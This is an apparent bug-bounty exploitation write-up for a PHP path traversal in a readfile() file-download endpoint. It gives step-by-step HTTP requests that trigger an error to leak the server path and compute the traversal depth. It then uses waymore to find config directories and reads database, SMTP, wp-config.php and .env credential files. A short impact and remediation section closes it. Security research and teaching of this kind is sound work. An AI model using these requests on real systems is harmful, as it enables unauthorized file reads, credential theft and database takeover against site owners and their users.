# PHP readfile() Path Traversal to Database Credential Theft via Error Path Disclosure

## Overview

PHP file-serving endpoint passing user `filename` to `readfile()` without sanitization → arbitrary file read. Two-step escalation:

1. **Error-message path disclosure** — malformed filename triggers PHP error revealing absolute path → calculate exact traversal depth.
2. **Historical URL discovery** — `waymore` finds historical paths exposing config dirs → aim traversal at credential files.

## Indicators of Vulnerability

- PHP endpoints with `readfile()`, `file_get_contents()`, `include()`, `fopen()` + user `filename`/`file`/`path`/`doc` param
- PHP errors in responses with absolute paths (`/home/hosting_users/.../`)
- waymore/archive showing historical URLs with config subdirs (`/mysql/`, `/config/`, `/db/`)

## Exploitation Methodology

### Step 1 — Confirm traversal primitive

```
GET /program/pdf/pdf_install.php?filename=index.php
```
Successful response → `readfile()` resolves relative paths from script dir, no sanitization.

### Step 2 — Trigger error to disclose absolute path

```
GET /program/pdf/pdf_install.php?filename=nonexistent_xyzabc.txt
# Warning: readfile(/home/hosting_users/<account>/www/program/pdf/nonexistent_xyzabc.txt): failed to open stream
```

Count components → traversal depth.

### Step 3 — Verify depth

```
GET /program/pdf/pdf_install.php?filename=../../index.php
# Expected: 57–200 KB file download — confirms two-level traversal reaches document root
```

### Step 4 — Discover config paths via waymore

```bash
waymore -i target.example.com -mode U -oU urls.txt && grep -E '/(mysql|config|db|conf|settings)/' urls.txt
```

### Step 5 — Read database config

```
GET /program/pdf/pdf_install.php?filename=../../mysql/db_config.php
```

```php
$DBCONF[host]   = "localhost";
$DBCONF[dbname] = "<database_name>";
$DBCONF[user]   = "<db_username>";
$DBCONF[passwd] = "<db_password>";
```

### Step 6 — Enumerate additional credential files

```
GET /program/pdf/pdf_install.php?filename=../../config/smtp.php
GET /program/pdf/pdf_install.php?filename=../../config/mail.php
GET /program/pdf/pdf_install.php?filename=../../../wp-config.php
GET /program/pdf/pdf_install.php?filename=../../.env
```

## Impact

- **DB access** — full r/w to all tables (user data, sessions, PII)
- **SMTP credential theft** → send email as trusted address
- **Source code disclosure** → hardcoded secrets, internal API keys

**P1 / Critical** — credential theft = ATO at infrastructure level.

## Key Takeaways

- `readfile()` must never accept unsanitized user input — allowlist filenames or server-side ID lookup
- PHP errors suppressed in production (`display_errors = Off`) — leaked paths still exploitable info disclosure
- Error path disclosure + waymore historical = removes blind guessing
- Configs in document root = anti-pattern; credentials should live outside web root
- waymore is passive, zero-noise (queries Wayback CDX, Common Crawl, OTX, URLScan, VirusTotal)
